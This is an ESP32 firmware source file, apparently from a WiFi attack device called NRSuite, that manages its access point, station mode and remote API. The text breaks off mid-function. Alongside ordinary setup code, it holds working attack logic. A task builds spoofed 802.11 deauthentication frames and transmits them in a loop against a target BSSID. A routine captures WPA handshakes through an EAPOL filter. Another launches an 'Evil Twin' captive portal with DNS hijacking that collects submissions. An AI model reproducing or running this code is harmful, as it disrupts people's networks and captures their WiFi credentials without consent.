#include "network_mode.h"
#if NRSUITE_ENABLE_NETWORK_MODE
#include "NrDebugLog.h"
#include "core/regulatory.h"
#include "core/wifi_band.h"
#include "core/wifi_channels.h"
#include "portal.h"
#include "remote_scan.h"
#include "remote_handshake_capture.h"
#include "sniffer.h"
#include "storage_fs.h"

#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_netif.h>
#include <esp_system.h>
#include <esp_heap_caps.h>
#include <mbedtls/sha256.h>
#include <mbedtls/base64.h>
#include <Preferences.h>

namespace {
constexpr uint16_t NETWORK_API_PORT = 80;
constexpr uint32_t STA_POLL_INTERVAL_MS = 1000;
constexpr uint8_t AP_START_ATTEMPTS = 3;
constexpr uint32_t AP_RESET_SETTLE_MS = 250;
constexpr uint32_t AP_RETRY_SETTLE_MS = 600;
constexpr const char* NVS_NAMESPACE = "nrsuite";
constexpr const char* AP_NETIF_KEY = "WIFI_AP_DEF";

uint32_t largestFreeBlock8Bit() {
    return static_cast<uint32_t>(heap_caps_get_largest_free_block(MALLOC_CAP_8BIT));
}

const char* resetReasonName(esp_reset_reason_t reason) {
    switch (reason) {
        case ESP_RST_POWERON: return "poweron";
        case ESP_RST_EXT: return "external";
        case ESP_RST_SW: return "software";
        case ESP_RST_PANIC: return "panic";
        case ESP_RST_INT_WDT: return "interrupt_watchdog";
        case ESP_RST_TASK_WDT: return "task_watchdog";
        case ESP_RST_WDT: return "watchdog";
        case ESP_RST_DEEPSLEEP: return "deepsleep";
        case ESP_RST_BROWNOUT: return "brownout";
        case ESP_RST_SDIO: return "sdio";
        default: return "unknown";
    }
}

bool apDhcpStarted() {
    esp_netif_t* netif = esp_netif_get_handle_from_ifkey(AP_NETIF_KEY);
    if (!netif) return false;
    esp_netif_dhcp_status_t status = ESP_NETIF_DHCP_INIT;
    return esp_netif_dhcps_get_status(netif, &status) == ESP_OK &&
           status == ESP_NETIF_DHCP_STARTED;
}

bool ensureApDhcpStarted() {
    esp_netif_t* netif = esp_netif_get_handle_from_ifkey(AP_NETIF_KEY);
    if (!netif) return false;
    if (apDhcpStarted()) return true;
    // A power-cycle boot can leave the AP interface created but its DHCP
    // server not yet running. Restart it explicitly before reporting success.
    esp_netif_dhcps_stop(netif);
    delay(20);
    if (esp_netif_dhcps_start(netif) != ESP_OK) return false;
    delay(20);
    return apDhcpStarted();
}

bool isAllowed2gChannel(uint8_t channel) {
    if (channel < 1 || channel > 14) return false;
    wifi_country_t country = {};
    if (esp_wifi_get_country(&country) != ESP_OK) return true;
    if (country.nchan == 0) return true;
    return channel >= country.schan &&
           channel < static_cast<uint16_t>(country.schan) + country.nchan;
}

bool isAllowedWifiChannel(uint8_t channel) {
    if (!wifi_channels::isValidChannel(channel)) return false;
    String error;
    return regulatory::validateChannel(channel, error);
}

void bytesToHex(const uint8_t* data, size_t len, char* out, size_t outSize) {
    static const char kHex[] = "0123456789abcdef";
    if (!out || outSize == 0) return;
    const size_t required = len * 2 + 1;
    if (outSize < required) {
        out[0] = '\0';
        return;
    }
    for (size_t i = 0; i < len; ++i) {
        out[i * 2] = kHex[(data[i] >> 4) & 0x0F];
        out[i * 2 + 1] = kHex[data[i] & 0x0F];
    }
    out[len * 2] = '\0';
}

bool hexToBytes(const char* hex, uint8_t* out, size_t outLen) {
    if (!hex || !out || strlen(hex) != outLen * 2) return false;
    auto nibble = [](char c) -> int {
        if (c >= '0' && c <= '9') return c - '0';
        if (c >= 'a' && c <= 'f') return c - 'a' + 10;
        if (c >= 'A' && c <= 'F') return c - 'A' + 10;
        return -1;
    };
    for (size_t i = 0; i < outLen; ++i) {
        const int hi = nibble(hex[i * 2]);
        const int lo = nibble(hex[i * 2 + 1]);
        if (hi < 0 || lo < 0) return false;
        out[i] = static_cast<uint8_t>((hi << 4) | lo);
    }
    return true;
}

bool constantTimeEqual(const uint8_t* a, const uint8_t* b, size_t len) {
    uint8_t diff = 0;
    for (size_t i = 0; i < len; ++i) diff |= static_cast<uint8_t>(a[i] ^ b[i]);
    return diff == 0;
}

void addApiHeaders(AsyncWebServerResponse* response) {
    if (!response) return;
    response->addHeader("Cache-Control", "no-store, no-cache, must-revalidate, max-age=0");
    response->addHeader("Pragma", "no-cache");
    response->addHeader("Expires", "0");
    response->addHeader("X-Content-Type-Options", "nosniff");
    response->addHeader("X-Frame-Options", "DENY");
    response->addHeader("Referrer-Policy", "no-referrer");
}

void emitNetworkDiag(BridgeProtocol* proto, const char* stage, const char* result,
                     const char* error = nullptr, int extra = -1) {
    if (!proto) return;
    JsonDocument event;
    event["stage"] = stage;
    event["result"] = result ? result : "";
    if (error && error[0]) event["error"] = error;
    if (extra >= 0) event["extra"] = extra;
    event["wifi_mode"] = static_cast<int>(WiFi.getMode());
    event["heap"] = ESP.getFreeHeap();
    event["uptime"] = millis();
    proto->sendEvent("network_diag", event);
}

String queryValue(AsyncWebServerRequest* request, const char* name,
                  const char* fallback = "") {
    if (!request || !name) return String(fallback ? fallback : "");
    const AsyncWebParameter* param = request->getParam(name);
    if (!param) return String(fallback ? fallback : "");
    return param->value();
}

bool queryBool(AsyncWebServerRequest* request, const char* name, bool fallback) {
    const String value = queryValue(request, name, "");
    if (value.isEmpty()) return fallback;
    if (value.equalsIgnoreCase("1") || value.equalsIgnoreCase("true") ||
        value.equalsIgnoreCase("yes") || value.equalsIgnoreCase("on")) {
        return true;
    }
    if (value.equalsIgnoreCase("0") || value.equalsIgnoreCase("false") ||
        value.equalsIgnoreCase("no") || value.equalsIgnoreCase("off")) {
        return false;
    }
    return fallback;
}

String randomHex(size_t byteCount) {
    uint8_t bytes[32];
    if (byteCount > sizeof(bytes)) byteCount = sizeof(bytes);
    esp_fill_random(bytes, byteCount);
    char hex[65];
    bytesToHex(bytes, byteCount, hex, sizeof(hex));
    return String(hex);
}
}  // namespace

NetworkModeManager networkMode;

void NetworkModeManager::begin(BridgeProtocol& proto, const char* deviceId,
                               const char* firmwareVersion, const char* chipName) {
    _proto = &proto;
    snprintf(_deviceId, sizeof(_deviceId), "%s", deviceId ? deviceId : "");
    snprintf(_firmwareVersion, sizeof(_firmwareVersion), "%s",
             firmwareVersion ? firmwareVersion : "");
    snprintf(_chipName, sizeof(_chipName), "%s", chipName ? chipName : "");

    loadPersistedConfig();
    loadApiKeyHash();
    if (_proto) {
        JsonDocument event;
        event["reset_reason"] = resetReasonName(esp_reset_reason());
        event["free_heap"] = ESP.getFreeHeap();
        event["min_free_heap"] = ESP.getMinFreeHeap();
        event["chip"] = _chipName;
        _proto->sendEvent("boot_info", event);
    }
    applyBootMode();
}

const char* NetworkModeManager::modeName() const {
    switch (_mode) {
        case Mode::AccessPoint: return "ap";
        case Mode::Station: return "sta";
        default: return "off";
    }
}

const char* NetworkModeManager::currentIp() const {
    static char ip[16];
    IPAddress address;
    if (_mode == Mode::AccessPoint) {
        address = WiFi.softAPIP();
    } else if (_mode == Mode::Station) {
        address = WiFi.localIP();
    } else {
        address = IPAddress(0, 0, 0, 0);
    }
    snprintf(ip, sizeof(ip), "%u.%u.%u.%u",
             address[0], address[1], address[2], address[3]);
    return ip;
}

const char* NetworkModeManager::ipAddress() const {
    return currentIp();
}

void NetworkModeManager::loadPersistedConfig() {
    Preferences prefs;
    if (!prefs.begin(NVS_NAMESPACE, true)) return;

    const uint8_t mode = prefs.getUChar("net_mode", 0);
    _mode = mode == 1 ? Mode::AccessPoint : (mode == 2 ? Mode::Station : Mode::Off);
    String ssid = prefs.getString("net_ssid", "");
    String password = prefs.getString("net_pass", "");
    _channel = prefs.getUChar("net_channel", 6);
    _hidden = prefs.getBool("net_hidden", false);
    _autoStart = prefs.getBool("net_auto_start", false);
    snprintf(_ssid, sizeof(_ssid), "%s", ssid.c_str());
    snprintf(_password, sizeof(_password), "%s", password.c_str());
    prefs.end();
}

bool NetworkModeManager::savePersistedConfig(bool autoStart) {
    Preferences prefs;
    if (!prefs.begin(NVS_NAMESPACE, false)) return false;
    prefs.putUChar("net_mode", static_cast<uint8_t>(_mode));
    prefs.putString("net_ssid", _ssid);
    prefs.putString("net_pass", _password);
    prefs.putUChar("net_channel", _channel);
    prefs.putBool("net_hidden", _hidden);
    prefs.putBool("net_auto_start", autoStart && _mode != Mode::Off);
    prefs.end();
    _autoStart = autoStart && _mode != Mode::Off;
    return true;
}

bool NetworkModeManager::loadApiKeyHash() {
    Preferences prefs;
    if (!prefs.begin(NVS_NAMESPACE, true)) return false;
    const String hash = prefs.getString("net_api_hash", "");
    const String keyId = prefs.getString("net_api_key_id", "");
    prefs.end();
    if (hash.length() != sizeof(_apiKeyHash) * 2 ||
        !hexToBytes(hash.c_str(), _apiKeyHash, sizeof(_apiKeyHash))) {
        _apiKeyConfigured = false;
        _apiKeyId[0] = '\0';
        return false;
    }
    snprintf(_apiKeyId, sizeof(_apiKeyId), "%s", keyId.c_str());
    _apiKeyConfigured = true;
    return true;
}

bool NetworkModeManager::saveApiKey(const char* token, const char* keyId) {
    if (!token || !keyId) return false;
    uint8_t digest[32];
    if (mbedtls_sha256(reinterpret_cast<const unsigned char*>(token), strlen(token),
                       digest, 0) != 0) {
        return false;
    }
    char hashHex[65];
    bytesToHex(digest, sizeof(digest), hashHex, sizeof(hashHex));

    Preferences prefs;
    if (!prefs.begin(NVS_NAMESPACE, false)) return false;
    prefs.putString("net_api_hash", hashHex);
    prefs.putString("net_api_key_id", keyId);
    prefs.end();

    memcpy(_apiKeyHash, digest, sizeof(_apiKeyHash));
    snprintf(_apiKeyId, sizeof(_apiKeyId), "%s", keyId);
    _apiKeyConfigured = true;
    return true;
}

void NetworkModeManager::restoreIdleAp() {
    if (WiFi.getMode() != WIFI_MODE_APSTA) {
        WiFi.mode(WIFI_MODE_APSTA);
        delay(150);
    }
    char idleSsid[28]{};
    char idlePass[9]{};
    static const char kIdleChars[] =
        "ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789";
    const uint32_t seed = esp_random();
    snprintf(idleSsid, sizeof(idleSsid), "NRSuite-Idle-%06x", seed & 0xffffff);
    for (size_t i = 0; i < 8; ++i) {
        idlePass[i] = kIdleChars[(seed >> ((i % 4) * 8)) % (sizeof(kIdleChars) - 1)];
    }
    idlePass[8] = '\0';
    WiFi.softAP(idleSsid, idlePass, 1, 1, 1);
}

void NetworkModeManager::disconnectStation() {
    WiFi.disconnect(true, false);
    _staConnected = false;
}

void NetworkModeManager::stop(bool disarmAutoStart) {
    const bool wasRunning = _running;
    _apiStopRequested = false;
    _apiStopRequestedAtMs = 0;
    if (!wasRunning) {
        // Scans and other radio modules call stop(false) as a no-op. Do not
        // touch WiFi state merely because a saved profile exists in NVS.
        if (disarmAutoStart) {
            _mode = Mode::Off;
            _autoStart = false;
            Preferences prefs;
            if (prefs.begin(NVS_NAMESPACE, false)) {
                prefs.putBool("net_auto_start", false);
                prefs.end();
            }
        }
        return;
    }

    _running = false;
    _mode = Mode::Off;
    _staConnected = false;
    _portalResourcesReleasePending = false;
    if (_networkStorageHeld) {
        StorageFs::instance().end();
        _networkStorageHeld = false;
    }
    _networkStorageLastUsedAtMs = 0;
#if NRSUITE_ENABLE_PORTAL
    portal.setApiCaptureEnabled(false);
#endif
    remoteHandshakeCapture.stop();
    emitNetworkDiag(_proto, "web_mode_stop", "begin", nullptr, 1);
    disconnectStation();
    WiFi.softAPdisconnect(true);
    WiFi.disconnect(false, false);
    esp_wifi_set_promiscuous(false);
    WiFi.scanDelete();
    delay(200);
    WiFi.mode(WIFI_AP_STA);
    delay(100);
    restoreIdleAp();
    emitNetworkDiag(_proto, "web_mode_stop", "radio_idle_restored", nullptr, 0);
    if (disarmAutoStart) {
        _autoStart = false;
        Preferences prefs;
        if (prefs.begin(NVS_NAMESPACE, false)) {
            prefs.putBool("net_auto_start", false);
            prefs.end();
        }
    }
    if (_proto && wasRunning) {
        JsonDocument event;
        event["mode"] = "off";
        _proto->sendEvent("network_mode_state", event);
    }
}

bool NetworkModeManager::startAccessPoint(const char* ssid, const char* password,
                                          uint8_t channel, bool hidden, bool autoStart,
                                          String& error) {
    String cleanSsid = ssid ? String(ssid) : String();
    cleanSsid.trim();
    const String pass = password ? String(password) : String();
    if (cleanSsid.isEmpty() || cleanSsid.length() > 32) {
        error = "invalid_ssid";
        return false;
    }
    if (!pass.isEmpty() && (pass.length() < 8 || pass.length() > 63)) {
        error = "invalid_password";
        return false;
    }
    if (!isAllowed2gChannel(channel)) {
        error = "invalid_channel";
        return false;
    }

    _running = false;
    _mode = Mode::Off;
    if (_networkStorageHeld) {
        StorageFs::instance().end();
        _networkStorageHeld = false;
    }
    _networkStorageLastUsedAtMs = 0;

    // Storage is mounted lazily before the first storage-backed operation. This
    // keeps the idle Remote Mode baseline high while still mounting before scans
    // and portal/capture allocations begin to fragment the heap.

    emitNetworkDiag(_proto, "ap_start", "begin", nullptr, channel);

    const IPAddress ip(192, 168, 4, 1);
    const IPAddress subnet(255, 255, 255, 0);
    const IPAddress leaseStart(192, 168, 4, 2);
    bool apReady = false;
    bool lastSoftApOk = false;
    bool lastConfigOk = false;
    bool lastDhcpOk = false;

    // Power-cycled boards can occasionally retain a half-initialized AP netif
    // or a stopped DHCP server. Retry the full AP bring-up and verify that the
    // DHCP server is actually running before reporting success.
    for (uint8_t attempt = 1; attempt <= AP_START_ATTEMPTS; ++attempt) {
        disconnectStation();
        WiFi.softAPdisconnect(true);
        delay(AP_RESET_SETTLE_MS);
        if (WiFi.getMode() != WIFI_MODE_APSTA) {
            WiFi.mode(WIFI_MODE_APSTA);
            delay(AP_RESET_SETTLE_MS);
        }

        lastSoftApOk = WiFi.softAP(
            cleanSsid.c_str(),
            pass.isEmpty() ? nullptr : pass.c_str(),
            channel,
            hidden ? 1 : 0,
            4);
        if (lastSoftApOk) {
            delay(80);
            lastConfigOk = WiFi.softAPConfig(ip, ip, subnet, leaseStart);
            delay(80);
            lastDhcpOk = ensureApDhcpStarted();
        } else {
            lastConfigOk = false;
            lastDhcpOk = false;
        }
        apReady = lastSoftApOk && lastConfigOk && lastDhcpOk &&
                  WiFi.softAPIP() == ip;
        NRSUITE_DEBUG_PRINTF(
            "[network] AP attempt %u/%u softap=%s config=%s dhcp=%s ip=%s\n",
            static_cast<unsigned>(attempt), static_cast<unsigned>(AP_START_ATTEMPTS),
            lastSoftApOk ? "ok" : "fail", lastConfigOk ? "ok" : "fail",
            lastDhcpOk ? "ok" : "fail", WiFi.softAPIP().toString().c_str());
        if (apReady) break;
        if (attempt < AP_START_ATTEMPTS) delay(AP_RETRY_SETTLE_MS);
    }

    emitNetworkDiag(_proto, "ap_start",
                    apReady ? "softap_ready" :
                    (lastSoftApOk ? "softap_failed" : "softap_start_failed"),
                    apReady ? nullptr : "softap_dhcp_start_failed", channel);
    if (!apReady) {
        restoreIdleAp();
        error = "softap_dhcp_start_failed";
        return false;
    }

    snprintf(_ssid, sizeof(_ssid), "%s", cleanSsid.c_str());
    snprintf(_password, sizeof(_password), "%s", pass.c_str());
    _channel = channel;
    _hidden = hidden;
    _mode = Mode::AccessPoint;
    _running = true;
    savePersistedConfig(autoStart);

    ensureApiServer();
    // Remote AP startup deliberately does not mount shared storage. Template
    // uploads, portal runtime, and capture reads take short-lived StorageFs
    // leases only when they actually touch msc_ffat.
    if (_proto) {
        JsonDocument event;
        event["mode"] = "ap";
        event["ip"] = currentIp();
        _proto->sendEvent("network_mode_state", event);
    }
    return true;
}

bool NetworkModeManager::startStation(const char* ssid, const char* password,
                                      bool autoStart, String& error) {
    String cleanSsid = ssid ? String(ssid) : String();
    cleanSsid.trim();
    const String pass = password ? String(password) : String();
    if (cleanSsid.isEmpty() || cleanSsid.length() > 32) {
        error = "invalid_ssid";
        return false;
    }
    if (pass.length() > 64) {
        error = "invalid_password";
        return false;
    }

    _running = false;
    _mode = Mode::Off;
    _staConnected = false;
    WiFi.softAPdisconnect(true);
    delay(150);
    restoreIdleAp();
    if (WiFi.getMode() != WIFI_MODE_APSTA) {
        WiFi.mode(WIFI_MODE_APSTA);
        delay(150);
    }
    WiFi.setAutoReconnect(true);
    WiFi.begin(cleanSsid.c_str(), pass.isEmpty() ? nullptr : pass.c_str());

    snprintf(_ssid, sizeof(_ssid), "%s", cleanSsid.c_str());
    snprintf(_password, sizeof(_password), "%s", pass.c_str());
    _channel = 0;
    _mode = Mode::Station;
    _running = true;
    savePersistedConfig(autoStart);
    if (_proto) {
        JsonDocument event;
        event["mode"] = "sta";
        event["ssid"] = _ssid;
        _proto->sendEvent("network_mode_state", event);
    }
    return true;
}

void NetworkModeManager::applyBootMode() {
    if (!_autoStart || _mode == Mode::Off || _ssid[0] == '\0') return;
    String error;
    if (_mode == Mode::AccessPoint) {
        startAccessPoint(_ssid, _password, _channel, _hidden, true, error);
    } else if (_mode == Mode::Station) {
        startStation(_ssid, _password, true, error);
    }
    if (!error.isEmpty() && _proto) {
        JsonDocument event;
        event["mode"] = modeName();
        event["error"] = error;
        _proto->sendEvent("network_mode_error", event);
    }
}

bool NetworkModeManager::restoreManagementAp() {
    if (!_running || _mode != Mode::AccessPoint || _ssid[0] == '\0') return false;
    WiFi.softAPdisconnect(true);
    delay(350);
    if (WiFi.getMode() != WIFI_MODE_APSTA) {
        WiFi.mode(WIFI_MODE_APSTA);
        delay(150);
    }
    String bandError;
    wifi_band::prepareForChannel(_channel, bandError);
    const bool ok = WiFi.softAP(
        _ssid,
        _password[0] == '\0' ? nullptr : _password,
        _channel,
        _hidden ? 1 : 0,
        4);
    if (ok) {
        const IPAddress ip(192, 168, 4, 1);
        WiFi.softAPConfig(ip, ip, IPAddress(255, 255, 255, 0));
    }
    return ok;
}

void NetworkModeManager::captureDeauthTaskFn(void* arg) {
    auto* self = static_cast<NetworkModeManager*>(arg);
    uint8_t frame[26] = {0xC0,0x00,0x00,0x00,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
                          0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,7};
    memcpy(frame + 10, self->_captureBssid, 6);
    memcpy(frame + 16, self->_captureBssid, 6);
    uint16_t seq = 0x0010;
    while (!self->_captureDeauthStop &&
           millis() - self->_captureStartedAtMs < self->_captureTimeoutMs) {
        for (int i = 0; i < 10 && !self->_captureDeauthStop; ++i) {
            frame[22] = seq & 0xFF;
            frame[23] = (seq >> 8) & 0xFF;
            esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), true);
            seq += 0x0010;
            delay(10);
        }
        if (ulTaskNotifyTake(pdTRUE, pdMS_TO_TICKS(3000)) > 0) break;
    }
    if (self->_captureDeauthExited) xSemaphoreGive(self->_captureDeauthExited);
    vTaskSuspend(NULL);
}

void NetworkModeManager::startCaptureDeauthTask() {
    if (_captureDeauthTask || !_captureDeauthEnabled) return;
    if (!_captureDeauthExited) {
        _captureDeauthExited = xSemaphoreCreateBinary();
    }
    if (_captureDeauthExited) {
        while (xSemaphoreTake(_captureDeauthExited, 0) == pdTRUE) {}
    }
    _captureDeauthStop = false;
    if (xTaskCreate(captureDeauthTaskFn, "capture_deauth", 3072, this, 1,
                    &_captureDeauthTask) != pdPASS) {
        _captureDeauthTask = nullptr;
    }
}

void NetworkModeManager::stopCaptureDeauthTask() {
    if (!_captureDeauthTask) return;
    _captureDeauthStop = true;
    xTaskNotifyGive(_captureDeauthTask);
    if (_captureDeauthExited) {
        xSemaphoreTake(_captureDeauthExited, pdMS_TO_TICKS(1500));
    }
    vTaskDelete(_captureDeauthTask);
    _captureDeauthTask = nullptr;
}

bool NetworkModeManager::ensureNetworkStorage(const char* reason) {
    if (!_networkStorageHeld) {
        const uint32_t heapBefore = ESP.getFreeHeap();
        const uint32_t largestBefore = largestFreeBlock8Bit();
        const uint16_t usersBefore = StorageFs::instance().users();
        _networkStorageHeld = StorageFs::instance().begin(true);
        if (_networkStorageHeld) {
            NRSUITE_DEBUG_PRINTF(
                "[network] storage lease acquired reason=%s heap=%lu->%lu largest=%lu->%lu users=%u\n",
                reason ? reason : "unknown",
                static_cast<unsigned long>(heapBefore),
                static_cast<unsigned long>(ESP.getFreeHeap()),
                static_cast<unsigned long>(largestBefore),
                static_cast<unsigned long>(largestFreeBlock8Bit()),
                static_cast<unsigned>(StorageFs::instance().users()));
        } else {
            NRSUITE_DEBUG_PRINTF(
                "[network] storage lease failed reason=%s error=%s native=%d heap=%lu largest=%lu users=%u\n",
                reason ? reason : "unknown",
                StorageFs::instance().lastError(),
                StorageFs::instance().lastNativeError(),
                static_cast<unsigned long>(ESP.getFreeHeap()),
                static_cast<unsigned long>(largestFreeBlock8Bit()),
                static_cast<unsigned>(usersBefore));
        }
    }
    if (_networkStorageHeld) touchNetworkStorage();
    return _networkStorageHeld;
}

void NetworkModeManager::touchNetworkStorage() {
    _networkStorageLastUsedAtMs = millis();
}

void NetworkModeManager::finishRemoteCapture(const char* error) {
    if (_captureActive) {
        stopCaptureDeauthTask();
        Sniffer::instance()->stop();
        remoteHandshakeCapture.stop();
    }
    _captureActive = false;
    if (error && error[0]) {
        snprintf(_remoteCaptureLastError, sizeof(_remoteCaptureLastError), "%s", error);
    } else {
        const RemoteHandshakeStatus capture = remoteHandshakeCapture.status();
        if (!capture.handshakeReady) {
            snprintf(_remoteCaptureLastError, sizeof(_remoteCaptureLastError), "%s",
                     capture.error[0] ? capture.error : "no_m1_m2_captured");
        } else {
            _remoteCaptureLastError[0] = '\0';
        }
    }
    restoreManagementAp();
    ensureApDhcpStarted();
    touchNetworkStorage();
    NRSUITE_DEBUG_PRINTF(
        "[network] remote_capture finished heap=%lu largest=%lu storage=%s users=%u\n",
        static_cast<unsigned long>(ESP.getFreeHeap()),
        static_cast<unsigned long>(largestFreeBlock8Bit()),
        StorageFs::instance().mounted() ? "mounted" : "unmounted",
        static_cast<unsigned>(StorageFs::instance().users()));
    emitNetworkDiag(_proto, "remote_capture",
                    remoteHandshakeCapture.status().handshakeReady ? "ready" : "finished",
                    _remoteCaptureLastError[0] ? _remoteCaptureLastError : nullptr,
                    _captureChannel);
}

void NetworkModeManager::processPendingRemoteCapture() {
    if (!_pendingCaptureStart) return;
    if (millis() - _pendingCaptureAtMs < 250) return;
    _pendingCaptureStart = false;
    if (_captureActive) return;

    _captureActive = true;
    _captureStartedAtMs = millis();
    _remoteCaptureLastError[0] = '\0';
    emitNetworkDiag(_proto, "remote_capture", "begin", nullptr, _captureChannel);

    // Ensure the shared storage mount exists before hiding the AP. The lazy
    // network lease keeps it available through capture and immediate download.
    if (!ensureNetworkStorage("remote_capture_start")) {
        finishRemoteCapture("storage_mount_failed");
        return;
    }
    NRSUITE_DEBUG_PRINTF(
        "[network] remote_capture storage ready heap=%lu largest=%lu storage_users=%u\n",
        static_cast<unsigned long>(ESP.getFreeHeap()),
        static_cast<unsigned long>(largestFreeBlock8Bit()),
        static_cast<unsigned>(StorageFs::instance().users()));

    // The management AP is deliberately hidden during capture so the phone
    // does not reconnect while the radio is busy deauthing/capturing.
    WiFi.softAPdisconnect(true);
    delay(200);
    if (WiFi.getMode() != WIFI_MODE_APSTA) {
        WiFi.mode(WIFI_MODE_APSTA);
        delay(100);
    }
    String bandError;
    if (!wifi_band::prepareForChannel(_captureChannel, bandError)) {
        finishRemoteCapture(bandError.c_str());
        return;
    }
    char hiddenSsid[28] = {};
    snprintf(hiddenSsid, sizeof(hiddenSsid), "NRSuite-Capture-%06lx",
             static_cast<unsigned long>(esp_random() & 0xFFFFFF));
    if (!WiFi.softAP(hiddenSsid, nullptr, _captureChannel, 1, 1)) {
        finishRemoteCapture("capture_ap_start_failed");
        return;
    }
    const IPAddress ip(192, 168, 4, 1);
    WiFi.softAPConfig(ip, ip, IPAddress(255, 255, 255, 0));
    ensureApDhcpStarted();

    if (!remoteHandshakeCapture.start(_captureSessionId, _captureBssid)) {
        const RemoteHandshakeStatus capture = remoteHandshakeCapture.status();
        finishRemoteCapture(capture.error[0] ? capture.error : "capture_start_failed");
        return;
    }
    Sniffer::instance()->setEapolFilter(true, _captureBssid);
    if (!Sniffer::instance()->startRemoteCaptureFixed(
            _captureChannel, _captureChannel > 14)) {
        finishRemoteCapture("capture_sniffer_start_failed");
        return;
    }
    startCaptureDeauthTask();
    emitNetworkDiag(_proto, "remote_capture", "capturing", nullptr, _captureChannel);
}

void NetworkModeManager::processPendingPortalAction() {
    if (_pendingPortalAction == PendingPortalAction::None) return;
    if (millis() - _pendingPortalActionAtMs < 350) return;
    const PendingPortalAction action = _pendingPortalAction;
    _pendingPortalAction = PendingPortalAction::None;

#if NRSUITE_ENABLE_PORTAL
    if (action == PendingPortalAction::Start) {
        String error;
        _portalResourcesReleasePending = false;
        // Remote portal sessions expose bounded captured events/submissions via
        // the authenticated API. This state is reset at the start of each
        // remote session and retained after stop until the next session.
        portal.setApiCaptureEnabled(true);
        // Remote Evil Twin is attach-only. It must not allocate the handshake
        // capture queue, worker stack, PCAP file, or storage lease while the
        // portal/deauth tasks are active. Attached handshakes are downloaded
        // ahead of time and passed to the portal as read-only handshake_id
        // context. Stop any stale worker from the standalone capture module.
        remoteHandshakeCapture.stop();
        if (!wifi_band::prepareForChannel(_pendingPortalChannel, error)) {
            snprintf(_remotePortalLastError, sizeof(_remotePortalLastError),
                     "%s", error.isEmpty() ? "band_mode_setup_failed" : error.c_str());
            restoreManagementAp();
            emitNetworkDiag(_proto, "remote_portal_start", "failed",
                            _remotePortalLastError, _pendingPortalChannel);
            return;
        }
        if (_pendingPortalHasTarget) {
            emitNetworkDiag(_proto, "remote_portal_attach_only", "ready",
                            nullptr, _pendingPortalChannel);
        }
        const bool started = portal.start(
            _pendingPortalSsid,
            _pendingPortalChannel,
            _pendingPortalHasTarget ? _pendingPortalTargetBssid : nullptr,
            _pendingPortalShowNotice,
            &error,
            _pendingPortalDnsHijack,
            _pendingPortalIdleKickSeconds);
        if (!started) {
            remoteHandshakeCapture.stop();
            _activePortalMode[0] = '\0';
            _activePortalSessionId = 0;
            snprintf(_remotePortalLastError, sizeof(_remotePortalLastError),
                     "%s", error.isEmpty() ? "portal_start_failed" : error.c_str());
            restoreManagementAp();
            emitNetworkDiag(_proto, "remote_portal_start", "failed",
                            _remotePortalLastError, _pendingPortalChannel);
        } else {
            snprintf(_activePortalMode, sizeof(_activePortalMode), "%s",
                     _pendingPortalMode);
            _activePortalSessionId = static_cast<uint32_t>(millis());
            if (_activePortalSessionId == 0) _activePortalSessionId = 1;
            snprintf(_activeHandshakeId, sizeof(_activeHandshakeId), "%s",
                     _pendingHandshakeId);
            _remotePortalLastError[0] = '\0';
            emitNetworkDiag(_proto, "remote_portal_start", "portal_started",
                            nullptr, _pendingPortalChannel);
        }
    } else if (action == PendingPortalAction::Stop) {
        portal.stop();
        _activePortalMode[0] = '\0';
        _activePortalSessionId = 0;
        _activeHandshakeId[0] = '\0';
        remoteHandshakeCapture.stop();
        const bool restored = restoreManagementAp();
        touchNetworkStorage();
        _portalResourcesReleasePending = true;
        _portalResourcesReleaseAtMs = millis();
        NRSUITE_DEBUG_PRINTF(
            "[network] remote_portal_stop heap=%lu largest=%lu storage=%s users=%u\n",
            static_cast<unsigned long>(ESP.getFreeHeap()),
            static_cast<unsigned long>(largestFreeBlock8Bit()),
            StorageFs::instance().mounted() ? "mounted" : "unmounted",
            static_cast<unsigned>(StorageFs::instance().users()));
        emitNetworkDiag(_proto, "remote_portal_stop",
                        restored ? "management_ap_restored" : "management_ap_restore_failed",
                        restored ? nullptr : "management_ap_restore_failed", 0);
    }
#endif
}

void NetworkModeManager::processPendingRemoteScan() {
    if (!_remoteScanRequested || _remoteScanRunning) return;
    if (millis() - _remoteScanRequestedAtMs < 250) return;
    _remoteScanRequested = false;
    _remoteScanRunning = true;
    uint32_t scanId = 0;
    size_t count = 0;
    String error;
    const bool ok = runRemoteWifiScan(
        _remoteScanBandMode,
        _remoteScanSettleMs,
        _remoteScanDwellMs,
        scanId,
        count,
        error);
    _remoteScanRunning = false;
    if (ok) {
        _remoteScanId = scanId;
        _remoteScanCount = count;
        _remoteScanError[0] = '\0';
    } else {
        _remoteScanId = 0;
        _remoteScanCount = 0;
        snprintf(_remoteScanError, sizeof(_remoteScanError), "%s",
                 error.isEmpty() ? "scan_failed" : error.c_str());
    }
}

void NetworkModeManager::update() {
    if (_rebootRequested && static_cast<int32_t>(millis() - _rebootAtMs) >= 0) {
        NRSUITE_DEBUG_PRINTF("[network] remote reboot requested heap=%lu\n",
                             static_cast<unsigned long>(ESP.getFreeHeap()));
        esp_restart();
    }
    // Keep the first successful storage mount for the rest of the Remote Mode
    // session. S3 FFat remount after an idle unmount is not reliable under the
    // remaining heap fragmentation, so releasing it here breaks later scans,
    // uploads, captures, and downloads until a reboot. Stop Remote Mode to
    // release the mount and recover the higher idle heap baseline.
    if (_portalResourcesReleasePending &&
        millis() - _portalResourcesReleaseAtMs >= 8000U &&
        _pendingPortalAction == PendingPortalAction::None &&
        !portal.isRunning()) {
        _portalResourcesReleasePending = false;
        portal.setRemoteUploadStorageHold(false);
        portal.setApiCaptureEnabled(false);
        NRSUITE_DEBUG_PRINTF(
            "[network] portal idle resources released heap=%lu largest=%lu storage=%s users=%u\n",
            static_cast<unsigned long>(ESP.getFreeHeap()),
            static_cast<unsigned long>(largestFreeBlock8Bit()),
            StorageFs::instance().mounted() ? "mounted" : "unmounted",
            static_cast<unsigned>(StorageFs::instance().users()));
    }
    processPendingRemoteCapture();
    processPendingPortalAction();
    processPendingRemoteScan();
    if (_apiStopRequested) {
        if (millis() - _apiStopRequestedAtMs >= 400) {
            _apiStopRequested = false;
            stop(true);
        }
        return;
    }

    if (_captureActive &&
        millis() - _captureStartedAtMs >= _captureTimeoutMs) {
        finishRemoteCapture(nullptr);
        return;
    }

    if (_running && _mode == Mode::AccessPoint &&
